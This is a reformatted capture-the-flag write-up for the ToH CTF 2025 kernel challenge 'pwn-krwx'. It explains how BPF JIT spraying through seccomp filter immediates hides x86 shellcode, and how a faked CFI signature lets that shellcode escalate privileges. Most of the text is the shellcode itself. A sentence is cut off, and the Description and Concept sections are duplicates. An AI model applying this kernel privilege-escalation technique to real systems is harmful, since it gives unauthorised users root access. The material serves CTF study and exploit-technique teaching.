# ToH CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0AE98CE8C94A29AA`
> Repository: TowerofHanoi/ToH-CTF-2025-Challenges
> Original path: pwn/pwn-krwx/solution/writeup.md
> Source: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/pwn/pwn-krwx/solution/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** ToH CTF 2025 Challenges
**Difficulty:** 

## Description

The vulnerability is very easy to spot. By interacting with the module you can read, write and call, just once, a pointer to a function (function prototype void (*) (void)). Keep in mind that CONFIG_BPF_JIT is defined, that unprivileged_bpf_disabled=1 and that cfi=norand.

## Concept

The vulnerability is very easy to spot. By interacting with the module you can read, write and call, just once, a pointer to a function (function prototype void (*) (void)). Keep in mind that CONFIG_BPF_JIT is defined, that unprivileged_bpf_disabled=1 and that cfi=norand.

## Objective

Reproduce the documented solution for ToH CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Shellcode

## Tools

gdb

## Phases

### exploitation: Shellcode

By using the "load 32 bit immediate" instruction (BPF_STMT(BPF_LD | BPF_IMM, imm32)) we can load arbitrarily 4 bytes into a register. This will be jitted to mov eax, imm32. At this point we can jump one byte after the start of a mov eax, imm32 instruction of seccomp filter to execute arbitrary shellcode. You also have to fake the function signature (it has to be 0xf bytes before the function's start). The module does not allow you to call the arbitrary function again so you have to escalate priv

```c
pop rbx
pop rbx
jmp $+3

pop rbx
pop rbx
jmp $+3

pop rdi
pop rdi
jmp $+3

pop rdi
pop rdi
jmp $+3

pop rdi
nop
jmp $+3

sub ebx, edx
jmp $+3

push rbx
nop
jmp $+3

xchg rsp, rax
jmp $+3

add al, 0xc
jmp $+3

xor ecx, ecx
jmp $+3

not ecx
jmp $+3

xchg rsp, rax
jmp $+3

push rcx
nop
jmp $+3

xchg rsp, rax
jmp $+3

sub al, 0x4
jmp $+3

xchg rsp, rax
jmp $+3

xor ecx, ecx
jmp $+3

xor eax, eax
jmp $+3

mov cl, 0x8
jmp $+3

add al, 0x01
jmp $+3

shl eax, cl 
jmp $+3

add al, 0x97
jmp $+3

shl eax, cl 
jmp $+3

add al, 0xb8
jmp $+3

shl eax, cl 
jmp $+3

add al, 0x50
jmp $+3

add ebx, eax
jmp $+3

push rax
push rax
jmp $+3

push rax
push rbx
jmp $+3

xchg rsp, rax
jmp $+3

add al, 0xc
jmp $+3

xor ecx, ecx
jmp $+3

not ecx
jmp $+3

xchg rsp, rax
jmp $+3

push rcx
nop
jmp $+3

xchg rsp, rax
jmp $+3

sub al, 0x4
jmp $+3

xchg rsp, rax
jmp $+3

pop rdi
pop rax
jmp $+3

pop rax
pop rax
jmp $+3

pop rax
nop
jmp $+3

call rax
jmp $+3

pop rax
... ; 29 times
pop rax
ret
```

## Source

- Repository: `TowerofHanoi/ToH-CTF-2025-Challenges`
- Path: `pwn/pwn-krwx/solution/writeup.md`
- Commit: `c1e728b67ba618447b38bc69a53f81cfa64cd274`
- URL: https://github.com/TowerofHanoi/ToH-CTF-2025-Challenges/blob/c1e728b67ba618447b38bc69a53f81cfa64cd274/pwn/pwn-krwx/solution/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
